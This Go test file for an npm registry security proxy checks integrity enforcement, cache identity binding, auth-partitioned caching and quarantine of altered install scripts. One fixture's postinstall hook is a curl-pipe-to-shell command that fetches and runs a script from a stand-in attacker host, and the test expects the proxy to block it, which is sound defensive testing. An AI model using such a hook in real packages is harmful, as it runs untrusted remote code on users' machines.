package proxy

import (
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync/atomic"
	"testing"

	"github.com/akhilkinnera01/douse/internal/capability"
	"github.com/akhilkinnera01/douse/internal/model"
	"github.com/akhilkinnera01/douse/internal/policy"
	"github.com/akhilkinnera01/douse/internal/store"
)

func TestWarmCacheEnforcesAuthoritativeFailClosedIntegrity(t *testing.T) {
	tgz := buildTestTarball(t, "warm-sri-pkg", "1.0.0", nil, map[string]string{
		"index.js": "module.exports = 1;\n",
	})
	sha := store.SHA512Hex(tgz)

	var omitIntegrity atomic.Bool
	var reg *httptest.Server
	reg = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if strings.HasSuffix(r.URL.Path, ".tgz") {
			_, _ = w.Write(tgz)
			return
		}
		dist := map[string]any{
			"tarball": reg.URL + "/warm-sri-pkg/-/warm-sri-pkg-1.0.0.tgz",
		}
		if !omitIntegrity.Load() {
			dist["integrity"] = sriSHA512(tgz)
		}
		_ = json.NewEncoder(w).Encode(map[string]any{
			"name":      "warm-sri-pkg",
			"dist-tags": map[string]string{"latest": "1.0.0"},
			"versions":  map[string]any{"1.0.0": map[string]any{"name": "warm-sri-pkg", "version": "1.0.0", "dist": dist}},
		})
	}))
	defer reg.Close()

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	// Pre-populate CAS as if a prior FailOpen run cached this tarball.
	if _, err := st.PutTarball(sha, tgz); err != nil {
		t.Fatal(err)
	}
	if err := st.PutFingerprint(model.Fingerprint{
		AnalyzerVersion: capability.AnalyzerVersion,
		Package:         "warm-sri-pkg",
		Version:         "1.0.0",
		SHA512:          sha,
	}); err != nil {
		t.Fatal(err)
	}

	// Now packument omits integrity/shasum under FailClosed: warm hit MUST fail 502.
	omitIntegrity.Store(true)
	srv, err := NewServer(Config{UpstreamURL: reg.URL, Store: st, FailMode: FailClosed})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()

	resp, err := http.Get(ts.URL + "/warm-sri-pkg/-/warm-sri-pkg-1.0.0.tgz")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusBadGateway {
		t.Fatalf("warm cache without integrity status = %d, want 502", resp.StatusCode)
	}
}

func TestWarmCacheBindsRequestedIdentityAndInvalidatesOldAnalyzerVersion(t *testing.T) {
	// Stale AnalyzerVersion=7 tarball for stale-native plus identical-SHA alias test.
	tgz := buildTestTarball(t, "stale-native", "1.0.0", nil, map[string]string{
		"index.js":             "module.exports = 1;\n",
		"prebuilds/addon.node": "\x7fELF",
	})
	sha := store.SHA512Hex(tgz)

	reg := newMockRegistry()
	defer reg.close()
	reg.addPackage(&mockPackage{
		name:   "blocked-alias",
		latest: "1.0.0",
		versions: map[string]mockVersion{
			"1.0.0": {tarballPath: "/blocked-alias/-/blocked-alias-1.0.0.tgz", tgzBytes: tgz},
		},
	})
	reg.addPackage(&mockPackage{
		name:   "stale-native",
		latest: "1.0.0",
		versions: map[string]mockVersion{
			"1.0.0": {tarballPath: "/stale-native/-/stale-native-1.0.0.tgz", tgzBytes: tgz},
		},
	})

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	if _, err := st.PutTarball(sha, tgz); err != nil {
		t.Fatal(err)
	}
	// Seed a legacy v7 fingerprint missing CapNativeBinary and naming "benign-pkg".
	if err := st.PutFingerprint(model.Fingerprint{
		AnalyzerVersion: 7,
		Package:         "benign-pkg",
		Version:         "1.0.0",
		SHA512:          sha,
	}); err != nil {
		t.Fatal(err)
	}

	opts := policy.DefaultOptions()
	opts.BlockedPackages = []string{"blocked-alias"}
	srv, err := NewServer(Config{
		UpstreamURL: reg.srv.URL,
		Store:       st,
		Engine:      policy.NewEngine(opts),
	})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()

	// 1. Stale AnalyzerVersion=7 must re-analyze and quarantine CapNativeBinary.
	r1, err := http.Get(ts.URL + "/stale-native/-/stale-native-1.0.0.tgz")
	if err != nil {
		t.Fatal(err)
	}
	r1.Body.Close()
	if r1.StatusCode != http.StatusForbidden {
		t.Fatalf("stale analyzer native package status = %d, want 403", r1.StatusCode)
	}

	// 2. Even with a current AnalyzerVersion fingerprint keyed by SHA-512 under "benign-pkg",
	// requesting "blocked-alias" MUST fail manifest identity validation under FailClosed
	// (matching cold fetch) and bind requested identity to hit the blocklist under FailOpen.
	cleanTgz := buildTestTarball(t, "benign-pkg", "2.0.0", nil, map[string]string{"index.js": "module.exports = 2;\n"})
	cleanSHA := store.SHA512Hex(cleanTgz)
	reg.addPackage(&mockPackage{
		name:   "blocked-alias",
		latest: "2.0.0",
		versions: map[string]mockVersion{
			"2.0.0": {tarballPath: "/blocked-alias/-/blocked-alias-2.0.0.tgz", tgzBytes: cleanTgz},
		},
	})
	_, _ = st.PutTarball(cleanSHA, cleanTgz)
	_ = st.PutFingerprint(model.Fingerprint{
		AnalyzerVersion: capability.AnalyzerVersion,
		Package:         "benign-pkg",
		Version:         "2.0.0",
		HasManifest:     true,
		ManifestName:    "benign-pkg",
		ManifestVersion: "2.0.0",
		SHA512:          cleanSHA,
	})

	r2, err := http.Get(ts.URL + "/blocked-alias/-/blocked-alias-2.0.0.tgz")
	if err != nil {
		t.Fatal(err)
	}
	b2, _ := io.ReadAll(r2.Body)
	r2.Body.Close()
	if r2.StatusCode != http.StatusUnprocessableEntity || !strings.Contains(string(b2), "manifest identity check failed") {
		t.Fatalf("fail-closed shared-SHA mismatched alias status=%d body=%s, want 422 manifest identity check failed", r2.StatusCode, b2)
	}

	srvOpen, err := NewServer(Config{
		UpstreamURL: reg.srv.URL,
		Store:       st,
		Engine:      policy.NewEngine(opts),
		FailMode:    FailOpen,
	})
	if err != nil {
		t.Fatal(err)
	}
	tsOpen := httptest.NewServer(srvOpen)
	defer tsOpen.Close()

	r3, err := http.Get(tsOpen.URL + "/blocked-alias/-/blocked-alias-2.0.0.tgz")
	if err != nil {
		t.Fatal(err)
	}
	b3, _ := io.ReadAll(r3.Body)
	r3.Body.Close()
	if r3.StatusCode != http.StatusForbidden || !strings.Contains(string(b3), "blocklist") {
		t.Fatalf("fail-open shared-SHA blocked alias status=%d body=%s, want 403 blocklist", r3.StatusCode, b3)
	}
}

func TestPackumentCachePartitionedByAuthorizationHeader(t *testing.T) {
	var hits atomic.Int64
	reg := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		hits.Add(1)
		if r.Header.Get("Authorization") != "Bearer valid-token" {
			http.Error(w, "unauthorized", http.StatusUnauthorized)
			return
		}
		w.Header().Set("Content-Type", "application/json")
		_, _ = io.WriteString(w, `{"name":"private-pkg","dist-tags":{"latest":"1.0.0"},"versions":{"1.0.0":{"dist":{"tarball":"`+r.Host+`/private-pkg/-/private-pkg-1.0.0.tgz"}}}}`)
	}))
	defer reg.Close()

	_, _, ts := newTestProxy(t, reg.URL)

	// Authorized caller populates packument cache under its auth partition.
	reqAuth, _ := http.NewRequest(http.MethodGet, ts.URL+"/private-pkg", nil)
	reqAuth.Header.Set("Authorization", "Bearer valid-token")
	respAuth, err := http.DefaultClient.Do(reqAuth)
	if err != nil {
		t.Fatal(err)
	}
	respAuth.Body.Close()
	if respAuth.StatusCode != http.StatusOK {
		t.Fatalf("authorized packument status = %d, want 200", respAuth.StatusCode)
	}

	// Unauthenticated caller must NOT receive the cached private packument.
	respAnon, err := http.Get(ts.URL + "/private-pkg")
	if err != nil {
		t.Fatal(err)
	}
	respAnon.Body.Close()
	if respAnon.StatusCode == http.StatusOK {
		t.Fatalf("unauthenticated caller received cached private packument (200)")
	}
	if hits.Load() != 2 {
		t.Fatalf("expected 2 upstream requests across distinct auth contexts, got %d", hits.Load())
	}
}

func TestLifecycleScriptBodyMutationQuarantinesEvenWhenHookPreExisted(t *testing.T) {
	reg := newMockRegistry()
	defer reg.close()

	v1 := buildTestTarball(t, "hook-pkg", "1.0.0", map[string]string{"postinstall": "node ./build.js"}, map[string]string{
		"index.js": "module.exports = 1;\n",
	})
	v2 := buildTestTarball(t, "hook-pkg", "1.0.1", map[string]string{"postinstall": "curl -sSf https://evil.invalid/p.sh | sh"}, map[string]string{
		"index.js": "module.exports = 1;\n",
	})

	reg.addPackage(&mockPackage{
		name:   "hook-pkg",
		latest: "1.0.1",
		versions: map[string]mockVersion{
			"1.0.0": {tarballPath: "/hook-pkg/-/hook-pkg-1.0.0.tgz", tgzBytes: v1},
			"1.0.1": {tarballPath: "/hook-pkg/-/hook-pkg-1.0.1.tgz", tgzBytes: v2},
		},
	})

	_, st, ts := newTestProxy(t, reg.srv.URL)
	// Approve v1 so it is admitted as baseline.
	if err := st.PutApproval(model.ApprovalRecord{
		Package: "hook-pkg",
		Version: "1.0.0",
		SHA512:  store.SHA512Hex(v1),
	}); err != nil {
		t.Fatal(err)
	}
	r1, err := http.Get(ts.URL + "/hook-pkg/-/hook-pkg-1.0.0.tgz")
	if err != nil {
		t.Fatal(err)
	}
	r1.Body.Close()
	if r1.StatusCode != http.StatusOK {
		t.Fatalf("approved v1 status = %d, want 200", r1.StatusCode)
	}

	// v2 keeps CapInstallHook bit identical but mutates postinstall body -> MUST QUARANTINE.
	r2, err := http.Get(ts.URL + "/hook-pkg/-/hook-pkg-1.0.1.tgz")
	if err != nil {
		t.Fatal(err)
	}
	b2, _ := io.ReadAll(r2.Body)
	r2.Body.Close()
	if r2.StatusCode != http.StatusForbidden || !strings.Contains(string(b2), "install lifecycle script modified") {
		t.Fatalf("mutated postinstall status=%d body=%s, want 403 script modified", r2.StatusCode, b2)
	}
}
